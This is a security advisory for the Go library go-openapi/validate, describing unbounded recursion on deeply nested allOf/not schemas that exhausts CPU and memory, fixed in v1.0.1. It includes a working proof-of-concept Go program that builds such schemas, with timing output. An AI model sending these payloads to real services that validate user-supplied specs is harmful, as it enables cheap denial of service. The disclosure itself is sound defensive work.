---
title: Deeply nested schemas make validate.Spec and AgainstSchema recurse without bound, exhausting CPU and memory
summary: A small OpenAPI document with allOf nested a few thousand levels deep can tie up a CPU core for tens of seconds, or eat gigabytes of memory, while go-openapi validates it.
ghsa: GHSA-57xm-4xm7-hqm3
repo: go-openapi/validate
severity: medium
cwes: [CWE-674]
ecosystem: go
packages:
  - { name: github.com/go-openapi/validate, affected: '<= v1.0.0', patched: v1.0.1 }
fixes:
  - https://github.com/go-openapi/validate/pull/306
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: fredbi, role: coordinator }
  - { login: fredbi, role: remediation_developer }
timeline:
  - { date: 2026-09-17, event: reported }
  - { date: 2026-10-20, event: patched }
  - { date: 2026-10-20, event: released, note: v1.0.1 }
  - { date: 2026-10-22, event: published }
links:
  - { label: v1.0.1 release notes, url: 'https://github.com/go-openapi/validate/releases/tag/v1.0.1' }
---

## Summary

`validate.Spec` and `validate.AgainstSchema` walk a schema's composition keywords (`allOf`, `anyOf`, `oneOf`, `not`) with no limit on recursion depth. A document whose definitions nest `allOf` a few thousand levels deep makes validation cost grow super-linearly, so a small input burns a lot of CPU and memory. Anyone validating an OpenAPI/Swagger document or a JSON schema that came from outside the program can be made to stall.

## Proof of concept

Fresh module against the published `v1.0.0`:

```
go mod init poc
go get github.com/go-openapi/validate@v1.0.0 github.com/go-openapi/loads@v0.25.2 github.com/go-openapi/strfmt@latest
```

```go
package main

import (
	"fmt"
	"strings"
	"time"

	"github.com/go-openapi/loads"
	"github.com/go-openapi/strfmt"
	"github.com/go-openapi/validate"
)

func nestedSpec(depth int) []byte {
	schema := strings.Repeat(`{"allOf":[`, depth) + `{"type":"object"}` + strings.Repeat(`]}`, depth)
	doc := `{"swagger":"2.0","info":{"title":"t","version":"0"},"paths":{},"definitions":{"X":` + schema + `}}`
	return []byte(doc)
}

func main() {
	for _, depth := range []int{200, 400, 800, 1600} {
		doc := nestedSpec(depth)
		loaded, _ := loads.Analyzed(doc, "2.0")
		start := time.Now()
		validate.Spec(loaded, strfmt.Default)
		fmt.Printf("depth=%d spec=%dKB validated in %s\n", depth, len(doc)/1024, time.Since(start).Round(time.Millisecond))
	}
}
```

Output on a normal laptop:

```
depth=200  spec=2KB  validated in 1.457s
depth=400  spec=4KB  validated in 4.361s
depth=800  spec=9KB  validated in 11.817s
depth=1600 spec=18KB validated in 40.759s
```

Doubling the depth roughly quadruples the time. An 18KB document takes ~40s. Deeper `not` nesting pushes resident memory past 2GB before it finishes. The nesting is bounded only by the JSON decoder's own depth limit, which still leaves plenty of room.

## Impact

A single small request can pin a CPU core for tens of seconds or exhaust memory, so a service that validates OpenAPI documents or JSON schemas supplied by its users (a spec registry, a gateway ingesting tenant specs, an online validator) can be knocked over cheaply. `AgainstSchema` shares the same missing guard: a deeply nested schema recurses without bound while the validator is being built, before any data is checked.
